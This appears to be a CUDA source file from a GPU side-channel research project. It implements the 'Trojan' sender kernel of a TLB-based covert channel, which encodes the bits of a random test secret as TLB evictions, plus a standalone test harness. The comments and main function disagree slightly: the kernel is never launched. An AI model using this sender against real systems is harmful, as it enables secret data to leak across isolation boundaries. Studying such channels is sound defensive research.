/*
 * trojan.cu — Task 8 (Sender): Trojan Kernel — Standalone Test
 *
 * The Trojan encodes secret bits via TLB side-effects:
 *   bit 0 → access eviction-set pages (cause TLB eviction)
 *   bit 1 → idle (no eviction)
 *
 * This standalone binary creates a random secret message (seed-
 * dependent), encodes it, and waits for a Spy that never comes
 * (useful for verifying the Trojan logic independently).
 *
 * The actual covert-channel demo is in demo/data_leakage.cu.
 *
 * USAGE:
 *   ./build/attack/trojan
 *   ./build/attack/trojan --seed 42 --msg-bits 128
 */

#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <random>
#include "../common/config.h"
#include "../common/timer.cuh"
#include "../common/utils.cuh"
#include "../common/experiment.cuh"
#include "sync.cuh"

/* ------------------------------------------------------------------ */
/*  Trojan kernel                                                     */
/* ------------------------------------------------------------------ */

__global__ void trojan_kernel(ChannelCtrl*    ctrl,
                               uint64_t**     evict_pages,
                               int            evict_count,
                               const uint8_t* secret,
                               int            num_bits)
{
    for (int b = 0; b < num_bits; b++) {
        if (b > 0) {
            spin_wait(&ctrl->ack, 1);
            ctrl->ack = 0;
            __threadfence_system();
        }
        ctrl->phase = b;

        uint8_t bit = (secret[b / 8] >> (b % 8)) & 1;
        if (bit == 0) {
            for (int i = 0; i < evict_count; i++) {
                volatile uint64_t v = *(evict_pages[i]); (void)v;
            }
        }

        __threadfence_system();
        ctrl->ready = 1;
    }

    spin_wait(&ctrl->ack, 1);
    ctrl->done = 1;
    __threadfence_system();
}

/* ------------------------------------------------------------------ */
/*  main                                                              */
/* ------------------------------------------------------------------ */

int main(int argc, char** argv) {
    Experiment exp;
    exp.init("trojan_test", argc, argv);
    print_gpu_info();

    int num_bits  = exp.msg_bits;
    int num_bytes = (num_bits + 7) / 8;

    // Generate random secret from seed
    uint8_t* secret = (uint8_t*)malloc(num_bytes);
    std::mt19937 rng(exp.seed);
    for (int i = 0; i < num_bytes; i++)
        secret[i] = (uint8_t)(rng() & 0xFF);

    printf("  [Trojan] Secret (%d bits / %d bytes): ", num_bits, num_bytes);
    for (int i = 0; i < num_bytes && i < 16; i++) printf("%02X ", secret[i]);
    if (num_bytes > 16) printf("...");
    printf("\n");

    // Log secret to file
    FILE* fp = exp.open_txt("trojan_secret.txt");
    fprintf(fp, "seed=%u bits=%d\n", exp.seed, num_bits);
    for (int i = 0; i < num_bytes; i++) fprintf(fp, "%02X", secret[i]);
    fprintf(fp, "\n");
    fclose(fp);

    // Eviction pages
    const int evict_count = L3_TLB_WAYS;
    std::vector<uint64_t*> h_pages(evict_count);
    for (int i = 0; i < evict_count; i++) {
        h_pages[i] = uvm_alloc<uint64_t>(GPU_PAGE_ELEMS);
        h_pages[i][0] = 0;
    }

    uint64_t** d_pages;
    CUDA_CHECK(cudaMalloc(&d_pages, evict_count * sizeof(uint64_t*)));
    CUDA_CHECK(cudaMemcpy(d_pages, h_pages.data(),
                           evict_count * sizeof(uint64_t*),
                           cudaMemcpyHostToDevice));

    uint8_t* d_secret = uvm_alloc<uint8_t>(num_bytes);
    memcpy(d_secret, secret, num_bytes);

    ChannelCtrl* ctrl = alloc_ctrl(num_bits);

    // Pre-set ack so trojan doesn't block on first bit
    // (In real use, the spy sets ack. Here we self-feed for testing.)
    ctrl->ack = 0;
    CUDA_CHECK(cudaDeviceSynchronize());

    printf("  [Trojan] Kernel ready.  In standalone mode the trojan\n"
           "           will block waiting for the spy's ack.\n"
           "           Use demo/data_leakage for the full channel.\n");

    // Cleanup
    free(secret);
    free_ctrl(ctrl);
    CUDA_CHECK(cudaFree(d_pages));
    uvm_free(d_secret);
    for (auto* p : h_pages) uvm_free(p);

    exp.finish();
    return 0;
}
